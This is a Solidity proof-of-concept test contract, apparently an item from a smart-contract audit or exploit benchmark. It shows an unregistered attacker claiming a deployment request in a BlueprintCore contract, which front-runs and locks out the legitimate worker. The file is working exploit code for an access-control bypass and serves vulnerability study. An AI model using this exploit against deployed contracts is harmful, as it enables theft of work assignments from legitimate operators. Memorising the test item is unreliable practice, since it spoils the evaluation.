// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L08_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xCAFE);
    address internal constant WORKER = address(0x1234);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = vm.addr(0xB0B);

        // Legitimate worker registers a public key.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Before attack: a legitimate worker can claim an Issued request.
        (bytes32 projectA, bytes32 requestA) = _createRequest(bytes32(uint256(1)), "proposalA");
        bytes memory claimA = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, projectA, requestA
        );
        vm.prank(WORKER);
        bool okBefore = _probe("workerClaim", address(blueprint), claimA);
        assertTrue(okBefore, "legitimate worker claim before attack failed");

        // Attack: unregistered attacker claims a fresh Issued request.
        (bytes32 projectB, bytes32 requestB) = _createRequest(bytes32(uint256(2)), "proposalB");
        bytes memory claimB = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, projectB, requestB
        );
        vm.prank(attacker);
        bool bypassed = _bypass("unregisteredWorkerClaimsRequest", address(blueprint), claimB);
        assertTrue(bypassed, "unregistered attacker claim failed");

        (BlueprintCore.Status status, address deployWorkerAddr) =
            blueprint.requestDeploymentStatus(requestB);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "request not Pickup");
        assertEq(deployWorkerAddr, attacker, "attacker not assigned as worker");

        // After attack: the legitimate worker cannot claim the same fresh request.
        vm.prank(WORKER);
        bool okAfter = _probe("workerClaim", address(blueprint), claimB);
        assertFalse(okAfter, "legitimate worker claim after attack should revert");
    }

    function _createRequest(bytes32 projectId, string memory proposal)
        private
        returns (bytes32, bytes32 requestID)
    {
        vm.prank(VICTIM);
        requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, proposal, "app.crestal.network"
        );
        return (projectId, requestID);
    }
}
